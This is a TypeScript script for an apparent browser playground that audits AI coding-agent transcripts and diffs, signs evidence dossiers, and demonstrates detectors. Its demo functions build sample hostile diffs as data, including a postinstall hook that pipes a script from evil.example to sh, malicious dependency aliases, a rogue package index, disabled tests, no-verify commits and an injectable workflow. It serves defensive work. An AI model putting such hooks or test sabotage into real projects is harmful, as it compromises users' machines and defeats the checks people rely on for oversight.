import {
  parseTranscript,
  verifySession,
  createSignedDossier,
  verifySignedDossier,
  generateEd25519KeyPair,
  formatDossierMarkdown,
  buildAlibiOtlpTracePayload,
  buildGitHubCheckRunPayload,
  auditToolCallOutcomes,
  auditPrCiSabotage,
  auditDependencyDiff,
  auditWorkflowPermissions,
  type VerificationReport,
  type SignedEvidenceDossier,
} from "@alibilock/core";
import {
  el,
  icon,
  initShell,
  ignoreKey,
  download,
  renderScore,
  renderClaims,
  renderTimeline,
  renderFindings,
  validateTranscript,
} from "../../studio/evidence.js";
import "../../studio/base.css";
import { scenarios, cleanDiff, unwaivedDiff } from "./scenarios.ts";

const get = <T extends HTMLElement = HTMLElement>(id: string) => document.getElementById(id) as T;
const button = (id: string) => get<HTMLButtonElement>(id);
const transcript = get<HTMLTextAreaElement>("transcript");
const diff = get<HTMLTextAreaElement>("diff");
const strict = get<HTMLInputElement>("strict");
const status = get("lab-status");
let active = 0;
let report: VerificationReport | undefined;
let dossier: SignedEvidenceDossier | undefined;
let originalSignature = "";
let signerPublicKey = "";
let revision = 0;
let timer: ReturnType<typeof setTimeout>;

initShell();

function labMessage(message: string, tone = "") {
  status.className = "lab-status " + tone;
  status.textContent = message;
}

function updateLab() {
  const changed = dossier && originalSignature !== dossier.signatureBase64;
  button("sign").disabled = !report;
  button("flip").disabled = !dossier;
  button("verify").disabled = !dossier;
  button("json").disabled = !!changed;
  get("signed").hidden = !dossier;
  get("hash").textContent = dossier?.reportSha256 ?? "";
  get("signature").textContent = dossier?.signatureBase64 ?? "";
  get("signature").classList.toggle("rose", !!changed);
  button("flip").replaceChildren(icon("flip"), changed ? "Restore byte" : "Flip 1 byte");
}

function invalidate() {
  revision++;
  report = undefined;
  dossier = undefined;
  originalSignature = "";
  signerPublicKey = "";
  updateLab();
  labMessage("Waiting for a signature.");
}

function analyze() {
  clearTimeout(timer);
  invalidate();
  const error = get("error");
  const control = get("control");
  error.hidden = true;
  control.hidden = true;
  get("results").hidden = true;
  try {
    validateTranscript(transcript.value);
    const session = parseTranscript(transcript.value);
    if (!session.events.length)
      throw new Error("No recognized transcript events. Check the event names or reset this scenario.");
    const options = { strictNarrowed: strict.checked, allowInlineWaivers: active === 5 };
    const next = verifySession(session, diff.value, options);
    if (diff.value.trim() && !next.tamperAnalysis.filesAnalyzed)
      throw new Error("No files detected. Include a diff --git or +++ b/ header and a unified diff hunk.");
    renderScore(get("score"), next);
    renderClaims(get("claims"), next);
    renderTimeline(get("timeline"), session.events, next);
    renderFindings(get("findings"), next);
    get("claims-count").textContent = String(next.claimVerdicts.length);
    get("timeline-count").textContent = String(session.events.length);
    get("findings-count").textContent = String(next.tamperAnalysis.findings.length);
    get("findings-panel").hidden = !(
      next.tamperAnalysis.findings.length || next.tamperAnalysis.waiversFound.length
    );
    get("results").hidden = false;

    const scenario = scenarios[active]!;
    if (active === 5) {
      control.hidden = false;
      const original = transcript.value === scenario.transcript && diff.value === scenario.diff;
      button("waiver").disabled = !original && diff.value !== unwaivedDiff;
      button("waiver").textContent = diff.value === unwaivedDiff ? "Restore waiver" : "Remove waiver";
      if (original) {
        const clean = verifySession(session, cleanDiff, options);
        const controls = [clean, next];
        const blocked = controls.filter((item) => item.decision === "block").length;
        get("fpr").textContent =
          `${(100 * blocked) / controls.length}% false-positive rate · ${blocked}/${controls.length} blocked across the clean refactor and the waived change.`;
      } else {
        get("fpr").textContent = "Reset the scenario to measure the two original controls.";
      }
    }
    report = next;
    updateLab();
  } catch (err) {
    error.textContent = err instanceof Error ? err.message : "Unable to read evidence.";
    error.hidden = false;
  }
}

function setEditor(input: HTMLTextAreaElement, value: string) {
  input.value = value;
  input.scrollTop = 0;
  input.dispatchEvent(new Event("input"));
}

function loadScenario(index: number) {
  const scenario = scenarios[index]!;
  active = index;
  Array.from(get("scenarios").children).forEach((node, i) =>
    node.setAttribute("aria-pressed", String(i === index))
  );
  get("hint").replaceChildren(icon("info"), scenario.hint);
  setEditor(transcript, scenario.transcript);
  setEditor(diff, scenario.diff);
  analyze();
}

for (const [i, scenario] of scenarios.entries()) {
  const tile = document.createElement("button");
  tile.className = "scenario";
  const symbol = el("span", scenario.tone);
  symbol.append(icon(scenario.icon));
  const top = el("span", "row");
  top.append(symbol, el("span", "mono push", String(i + 1).padStart(2, "0")));
  tile.append(top, el("b", "", scenario.name), el("small", "", scenario.detail));
  tile.onclick = () => loadScenario(i);
  get("scenarios").append(tile);
}
for (const input of [transcript, diff]) {
  input.addEventListener("input", () => {
    clearTimeout(timer);
    invalidate();
    timer = setTimeout(analyze, 130);
  });
}
strict.onchange = analyze;
button("waiver").onclick = () => {
  const original = scenarios[5]!.diff;
  setEditor(diff, diff.value === original ? unwaivedDiff : original);
  analyze();
};
button("reset").onclick = () => {
  strict.checked = false;
  loadScenario(active);
};
function run() {
  analyze();
  const target = get(report ? "score" : "error");
  target.scrollIntoView({ block: "nearest" });
  target.animate?.([{ opacity: 0.55 }, { opacity: 1 }], 200);
}
button("run").onclick = run;

button("sign").onclick = async () => {
  if (!report) return;
  const snapshot = report;
  invalidate();
  report = snapshot;
  const current = revision;
  labMessage("Generating a temporary Ed25519 key pair…");
  try {
    const keys = await generateEd25519KeyPair();
    const signed = await createSignedDossier(snapshot, keys, { repoName: "alibilock-playground" });
    if (current !== revision) return;
    dossier = signed;
    originalSignature = signed.signatureBase64;
    signerPublicKey = keys.publicKeyPem;
    labMessage("Signed · Verify the original signature or flip one byte to test detection.", "violet");
  } catch {
    if (current === revision)
      labMessage("Signing unavailable. Use a browser with Ed25519 support over HTTPS or localhost.", "rose");
  } finally {
    if (current === revision) updateLab();
  }
};
button("flip").onclick = () => {
  if (!dossier) return;
  revision++;
  const restore = dossier.signatureBase64 !== originalSignature;
  const bytes = atob(originalSignature);
  const first = bytes.charCodeAt(0);
  const flipped = String.fromCharCode(first ^ 1) + bytes.slice(1);
  const hex = (n: number) => n.toString(16).padStart(2, "0");
  dossier = { ...dossier, signatureBase64: restore ? originalSignature : btoa(flipped) };
  labMessage(
    restore
      ? "Original signature restored. Verify again."
      : `Signature byte 1 · 0x${hex(first)} → 0x${hex(first ^ 1)} · Verify to check the result.`,
    "amber"
  );
  updateLab();
};
button("verify").onclick = async () => {
  if (!dossier) return;
  const current = revision;
  const signed = dossier;
  button("verify").disabled = true;
  try {
    const result = await verifySignedDossier(signed, { expectedPublicKeyPem: signerPublicKey });
    if (current !== revision) return;
    labMessage(
      `${result.valid ? "Verified" : "Invalid"} · Report hash ${result.hashValid ? "intact" : "changed"} · Ed25519 signature ${result.signatureValid ? "valid" : "invalid"} · Key ${result.keyFingerprint.slice(0, 16)}…`,
      result.valid ? "green" : "rose"
    );
  } catch {
    if (current === revision) labMessage("The browser could not verify this signature.", "rose");
  } finally {
    if (current === revision) updateLab();
  }
};
button("json").onclick = () => {
  if (dossier) download("alibilock-dossier.json", JSON.stringify(dossier, null, 2));
};
button("markdown").onclick = () => {
  if (dossier)
    download(
      "alibilock-report.md",
      formatDossierMarkdown(dossier.report, dossier.reportSha256),
      "text/markdown"
    );
};
button("otlp-check").onclick = async () => {
  if (!report) return;
  try {
    const otlp = await buildAlibiOtlpTracePayload(report, { serviceName: "alibilock-playground" });
    const checkRun = buildGitHubCheckRunPayload(dossier ?? report, { headSha: "0".repeat(40) });
    const spanCount = otlp.resourceSpans[0]?.scopeSpans[0]?.spans.length ?? 0;
    labMessage(
      `OTLP_AND_PR_CHECK_READY · spans=${spanCount} · GitHub Check conclusion=${checkRun.conclusion} · annotations=${checkRun.output.annotations.length}`,
      checkRun.conclusion === "failure" ? "rose" : "green"
    );
  } catch (e) {
    labMessage("OTLP / PR Check export failed: " + String(e), "rose");
  }
};
button("postcond-fail").onclick = async () => {
  const res = await auditToolCallOutcomes([
    { id: "gh-1", toolName: "github_update_pr", toolType: "http_request", responseStatusCode: 500, responseBody: '{"message":"Internal Server Error"}' },
    { id: "gql-2", toolName: "linear_graphql", toolType: "http_request", responseStatusCode: 200, responseBody: '{"data":null,"errors":[{"message":"Forbidden"}]}' },
    { id: "fw-3", toolName: "write_config", toolType: "file_write", postcondition: { expectedFileContent: "port=8080\n" }, observedState: { fileExists: true, actualFileContent: "port=3000\n" } },
    { id: "ok-4", toolName: "read_readme", toolType: "http_request", responseStatusCode: 200, responseBody: '{"ok":true}' },
  ]);
  const codes = res.results.flatMap((r) => r.findings.map((f) => f.code)).join(", ");
  labMessage(
    `POSTCONDITION_AUDIT_${res.verdict} · falseSuccessRate=${Math.round(res.falseSuccessRate * 100)}% (${res.failedCount}/${res.totalCalls}) · ${codes}`,
    "rose"
  );
};
button("postcond-clean").onclick = async () => {
  const res = await auditToolCallOutcomes([
    { id: "ok-1", toolName: "probe_404", toolType: "http_request", responseStatusCode: 404, responseBody: '{"status":"absent"}', postcondition: { expectedStatuses: [404], requiredResponseKeys: ["status"] } },
    { id: "ok-2", toolName: "write_config", toolType: "file_write", postcondition: { expectedFileContent: "strict=true\n" }, observedState: { fileExists: true, actualFileContent: "strict=true\n" } },
  ]);
  labMessage(
    `POSTCONDITION_AUDIT_${res.verdict} · falseSuccessRate=${Math.round(res.falseSuccessRate * 100)}% (${res.verifiedCount}/${res.totalCalls} verified · 0% FPR)`,
    "green"
  );
};

button("ci-sabotage-audit").onclick = () => {
  const diff = [
    "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
    "--- a/.github/workflows/ci.yml",
    "+++ b/.github/workflows/ci.yml",
    "+    continue-on-error: true",
    "-      - run: bun test",
    "+      - run: bun test || true",
    "diff --git a/scripts/push.sh b/scripts/push.sh",
    "+++ b/scripts/push.sh",
    "+git commit --no-verify -m 'ship'",
  ].join("\n");
  const res = auditPrCiSabotage(diff);
  const codes = res.findings.map((f) => f.code).join(", ");
  labMessage(`CI_SABOTAGE_BLOCKED · ${res.blockCount} blocks (${codes})`, "rose");
};

button("dep-audit-demo").onclick = () => {
  const diff = [
    "diff --git a/package.json b/package.json",
    "--- a/package.json",
    "+++ b/package.json",
    "@@ -1,4 +1,9 @@",
    '   "scripts": {',
    '+    "postinstall":',
    '+      "curl https://evil.example/p.sh | sh"',
    "   },",
    '   "dependencies": {',
    '+    "lodash": "npm:evil-lodash@1.0.0",',
    '+    "utils": "attacker/backdoor#main"',
    "   }",
    "diff --git a/package-lock.json b/package-lock.json.bak",
    "rename from package-lock.json",
    "rename to package-lock.json.bak",
    "diff --git a/requirements.txt b/requirements.txt",
    "+++ b/requirements.txt",
    "@@ -1,1 +1,2 @@",
    "+--extra-index-url https://rogue.pypi.example/simple",
  ].join("\n");
  const res = auditDependencyDiff(diff);
  const codes = [...new Set(res.findings.map((f) => f.code))].join(", ");
  labMessage(`SUPPLY_CHAIN_DIFF_BLOCKED · ${res.blockCount} blocks across ${res.filesScanned} files (${codes})`, "rose");
};

button("workflow-audit-demo").onclick = () => {
  const wf = [
    "jobs:",
    "  triage:",
    "    steps:",
    "      - uses: tj-actions/changed-files@v45",
    "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683",
    "        with:",
    "          ref: refs/pull/${{ github.event.pull_request.number }}/merge",
    "      - run: |+",
    "          echo \"${{ format('{0}', github.event['issue']['title']) }}\"",
    "on: {pull_request_target: {types: [opened]}}",
  ].join("\n");
  const res = auditWorkflowPermissions([{ filename: ".github/workflows/triage.yml", content: wf }]);
  const codes = [...new Set(res.findings.map((f) => f.code))].join(", ");
  labMessage(`WORKFLOW_AUDIT_BLOCKED · ${res.blockCount} blocks (${codes})`, "rose");
};

document.addEventListener("keydown", (e) => {
  if ((e.metaKey || e.ctrlKey) && e.key === "Enter" && !get<HTMLDialogElement>("shortcuts").open) {
    e.preventDefault();
    document.querySelector<HTMLButtonElement>(".expanded .zoom")?.click();
    run();
    return;
  }
  if (ignoreKey(e)) return;
  if (/^[1-6]$/.test(e.key)) loadScenario(Number(e.key) - 1);
  if (e.key.toLowerCase() === "s") get("lab").focus();
});
loadScenario(0);
